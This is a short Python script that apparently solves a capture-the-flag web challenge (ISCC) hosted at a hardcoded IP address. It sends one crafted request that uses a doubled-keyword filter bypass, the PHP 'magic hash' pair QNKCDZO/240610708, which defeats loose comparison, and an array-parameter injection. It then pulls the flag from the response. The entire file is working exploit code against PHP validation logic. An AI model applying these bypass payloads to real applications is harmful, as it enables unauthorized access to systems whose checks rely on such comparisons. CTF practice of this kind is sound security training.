import re
import sys
import urllib.error
import urllib.parse
import urllib.request


DEFAULT_URL = "http://39.105.213.28:12601/"
STEP1_BYPASS = "kkeyey"
HASH_A = "QNKCDZO"
HASH_B = "240610708"
POST_KEY = "a[key]"
POST_VALUE = "1337"
FLAG_RE = re.compile(r"ISCC\{[^}]+\}")


def fetch_flag(base_url: str) -> str:
    query = urllib.parse.urlencode(
        {
            "step1": STEP1_BYPASS,
            "a": HASH_A,
            "b": HASH_B,
        }
    )
    body = urllib.parse.urlencode({POST_KEY: POST_VALUE}).encode()
    req = urllib.request.Request(
        f"{base_url}?{query}",
        data=body,
        method="POST",
        headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": "Mozilla/5.0",
        },
    )

    with urllib.request.urlopen(req, timeout=10) as resp:
        html = resp.read().decode("utf-8", errors="replace")

    match = FLAG_RE.search(html)
    if not match:
        raise ValueError("response did not contain an ISCC flag")
    return match.group(0)


def main() -> int:
    base_url = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_URL
    try:
        flag = fetch_flag(base_url.rstrip("/") + "/")
    except (urllib.error.URLError, TimeoutError, ValueError) as exc:
        print(f"[!] exploit failed: {exc}", file=sys.stderr)
        return 1

    print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
